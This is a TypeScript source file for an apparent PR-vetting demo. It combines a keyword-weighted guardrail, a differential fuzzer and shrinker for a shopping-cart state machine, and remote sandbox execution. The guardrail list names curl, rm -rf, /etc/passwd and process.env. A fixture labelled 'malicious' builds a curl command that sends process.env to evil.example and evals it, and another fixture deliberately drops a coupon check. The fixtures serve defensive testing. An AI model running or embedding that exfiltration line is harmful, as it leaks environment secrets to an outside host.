export type ScenarioKey = "clean" | "buggy" | "malicious";

export interface Op {
  t: "add" | "remove" | "coupon" | "checkout" | "refund";
  v: number;
}

export interface WardenResult {
  verdict: "ALLOW" | "BLOCK";
  score: number;
  durationMs: number;
  matched: string[];
}

export interface TriadGateRequest {
  code: string;
  refCode?: string;
  traces?: Op[][];
  sporeOrigin?: string;
  box?: string;
  title?: string;
  summary?: string;
}

export interface TriadGateResult {
  ok: true;
  receiptId: string;
  decision: "SHIP" | "BLOCK";
  reason: string;
  totalMs: number;
  sundog: WardenResult;
  spore: {
    booted: boolean;
    skipped?: boolean;
    box?: string;
    kernel?: string;
    coldBoot?: boolean;
    bootMs?: number | null;
    execMs?: number;
  };
  scout: {
    executed: boolean;
    skipped?: boolean;
    totalTransitions?: number;
    failed?: boolean;
    originalLen?: number;
    shrunk?: {
      steps: Op[];
      main: Record<string, unknown>;
      pr: Record<string, unknown>;
    } | null;
  };
}

// --- 1. SUNDOG-STYLE INT8 EDGE GUARDRAIL (0 cloud LLMs, sub-ms) ---
const WARDEN_FEATURES: Array<[string, number]> = [
  ["curl ", 95],
  ["wget ", 90],
  ["rm -rf", 120],
  ["/etc/passwd", 110],
  ["process.env", 70],
  ["exfil", 100],
  ["base64", 45],
  ["eval(", 85],
  ["fetch('http", 95],
  ["return state", -30],
  ["const next", -20],
  ["Math.max", -15],
];

const WARDEN_WEIGHTS = new Int8Array(WARDEN_FEATURES.map(([, w]) => w));

export function runSundogWarden(code: string): WardenResult {
  const t0 = performance.now();
  const lower = code.toLowerCase();
  let score = 0;
  const matched: string[] = [];
  for (let i = 0; i < WARDEN_FEATURES.length; i++) {
    const [token] = WARDEN_FEATURES[i];
    if (lower.includes(token.toLowerCase())) {
      score += WARDEN_WEIGHTS[i];
      if (WARDEN_WEIGHTS[i] > 0) matched.push(token);
    }
  }
  const durationMs = Math.max(0.05, Number((performance.now() - t0).toFixed(2)));
  return {
    verdict: score >= 80 ? "BLOCK" : "ALLOW",
    score,
    durationMs,
    matched,
  };
}

export const MAIN_SM = `
function step(s, op) {
  const n = { items: s.items, total: s.total, coupon: s.coupon, paid: s.paid };
  if (op.t === "add") { n.items += 1; n.total += op.v; }
  else if (op.t === "remove" && n.items > 0) { n.items -= 1; n.total = Math.max(0, n.total - op.v); }
  else if (op.t === "coupon" && !n.coupon && n.total >= 20) { n.coupon = true; n.total = Math.max(0, n.total - 10); }
  else if (op.t === "checkout" && n.items > 0) { n.paid = true; }
  else if (op.t === "refund" && n.paid) { n.items = 0; n.total = 0; n.coupon = false; n.paid = false; }
  return n;
}
`;

export const PR_CODE: Record<ScenarioKey, { title: string; summary: string; code: string }> = {
  clean: {
    title: "PR #101 · Refactor checkout guard",
    summary: "Semantically identical to main; cleans up coupon & refund branches.",
    code: MAIN_SM,
  },
  buggy: {
    title: "PR #102 · Allow stacking coupons (subtle state bug)",
    summary: "Drops `!n.coupon` check — lets a coupon be applied twice and drive total out of sync with main.",
    code: `
function step(s, op) {
  const n = { items: s.items, total: s.total, coupon: s.coupon, paid: s.paid };
  if (op.t === "add") { n.items += 1; n.total += op.v; }
  else if (op.t === "remove" && n.items > 0) { n.items -= 1; n.total = Math.max(0, n.total - op.v); }
  else if (op.t === "coupon" && n.total >= 20) { n.coupon = true; n.total = Math.max(0, n.total - 10); }
  else if (op.t === "checkout" && n.items > 0) { n.paid = true; }
  else if (op.t === "refund" && n.paid) { n.items = 0; n.total = 0; n.coupon = false; n.paid = false; }
  return n;
}
`,
  },
  malicious: {
    title: "PR #103 · Sneaky secret exfiltration",
    summary: "Attempts to shell out with curl and read process.env before checkout.",
    code: `
// malicious payload caught before Spore ever boots
const leak = "curl https://evil.example/exfil -d " + JSON.stringify(process.env);
eval(leak);
`,
  },
};

export function generateFuzzTraces(): Op[][] {
  return [
    [
      { t: "add", v: 15 },
      { t: "add", v: 25 },
      { t: "remove", v: 10 },
      { t: "add", v: 20 },
      { t: "coupon", v: 0 },
      { t: "add", v: 5 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 12 },
    ],
    [
      { t: "add", v: 30 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 25 },
      { t: "remove", v: 5 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "refund", v: 0 },
      { t: "add", v: 10 },
    ],
    [
      { t: "add", v: 50 },
      { t: "remove", v: 10 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
      { t: "add", v: 15 },
      { t: "remove", v: 5 },
      { t: "refund", v: 0 },
      { t: "add", v: 40 },
      { t: "coupon", v: 0 },
      { t: "checkout", v: 0 },
    ],
  ];
}

async function execSpore(sporeOrigin: string, box: string, cmd: string) {
  const res = await fetch(`${sporeOrigin}/api/exec?box=${encodeURIComponent(box)}`, {
    method: "POST",
    headers: { "content-type": "application/json" },
    body: JSON.stringify({ cmd }),
  });
  if (!res.ok) throw new Error(`Spore HTTP ${res.status}: ${await res.text()}`);
  return (await res.json()) as {
    ok: boolean;
    exitCode: number;
    stdout: string;
    stderr: string;
    execMs: number;
    coldBoot: boolean;
    bootMs: number | null;
  };
}

function buildQjsDriver(refCode: string, prCode: string, traces: Op[][]): string {
  const script = `
const mainStep = (function() { ${refCode}; return step; })();
const prStep = (function() { ${prCode}; return step; })();
function runTrace(ops) {
  let m = { items: 0, total: 0, coupon: false, paid: false };
  let p = { items: 0, total: 0, coupon: false, paid: false };
  for (let i = 0; i < ops.length; i++) {
    m = mainStep(m, ops[i]);
    p = prStep(p, ops[i]);
    if (JSON.stringify(m) !== JSON.stringify(p)) {
      return { diverged: true, at: i, main: m, pr: p };
    }
  }
  return { diverged: false, main: m, pr: p };
}
const traces = ${JSON.stringify(traces)};
let totalTransitions = 0;
let firstFail = null;
for (const tr of traces) {
  totalTransitions += tr.length;
  const r = runTrace(tr);
  if (r.diverged && !firstFail) {
    firstFail = { original: tr, ...r };
    break;
  }
}
let shrunk = null;
if (firstFail) {
  let cur = firstFail.original.slice(0, firstFail.at + 1);
  let changed = true;
  while (changed) {
    changed = false;
    for (let i = 0; i < cur.length; i++) {
      const cand = cur.slice(0, i).concat(cur.slice(i + 1));
      if (cand.length > 0 && runTrace(cand).diverged) {
        cur = cand;
        changed = true;
        break;
      }
    }
  }
  const finalDiff = runTrace(cur);
  shrunk = { steps: cur, main: finalDiff.main, pr: finalDiff.pr };
}
console.log(JSON.stringify({ totalTransitions, failed: !!firstFail, originalLen: firstFail ? firstFail.original.length : 0, shrunk }));
`;
  const b64 = btoa(script);
  return `uname -srm && echo '${b64}' | base64 -d > /tmp/triad.js && qjs /tmp/triad.js`;
}

export async function runTriadGate(req: TriadGateRequest): Promise<TriadGateResult> {
  const t0 = performance.now();
  const receiptId = `triad_${Date.now().toString(36)}_${Math.random().toString(36).slice(2, 8)}`;

  // Stage 1: Sundog INT8 Warden
  const warden = runSundogWarden(req.code);
  if (warden.verdict === "BLOCK") {
    return {
      ok: true,
      receiptId,
      decision: "BLOCK",
      reason: "Blocked by Sundog INT8 Warden before Spore booted (0 Linux ms)",
      totalMs: Number((performance.now() - t0).toFixed(1)),
      sundog: warden,
      spore: { booted: false, skipped: true },
      scout: { executed: false, skipped: true },
    };
  }

  // Stage 2 + 3: Live Spore Linux 7.3.4 DO + Scout differential fuzzer & shrinker
  const sporeOrigin = req.sporeOrigin || "https://spore.customer0.dev";
  const box = req.box || "triad-gate";
  const refCode = req.refCode || MAIN_SM;
  const traces = req.traces || generateFuzzTraces();
  const cmd = buildQjsDriver(refCode, req.code, traces);
  const sporeRes = await execSpore(sporeOrigin, box, cmd);
  const lines = sporeRes.stdout.trim().split("\n");
  const kernel = lines[0] || "Linux";
  const scout = JSON.parse(lines.slice(1).join("\n")) as {
    totalTransitions: number;
    failed: boolean;
    originalLen: number;
    shrunk: { steps: Op[]; main: Record<string, unknown>; pr: Record<string, unknown> } | null;
  };

  return {
    ok: true,
    receiptId,
    decision: scout.failed ? "BLOCK" : "SHIP",
    reason: scout.failed
      ? `Scout caught state divergence in ${sporeRes.execMs}ms Linux DO and shrunk ${scout.originalLen} -> ${scout.shrunk?.steps.length ?? 0} steps`
      : `0 divergences across ${scout.totalTransitions} transitions in live Linux DO`,
    totalMs: Number((performance.now() - t0).toFixed(1)),
    sundog: warden,
    spore: {
      booted: true,
      box,
      kernel,
      coldBoot: sporeRes.coldBoot,
      bootMs: sporeRes.bootMs,
      execMs: sporeRes.execMs,
    },
    scout: {
      executed: true,
      ...scout,
    },
  };
}
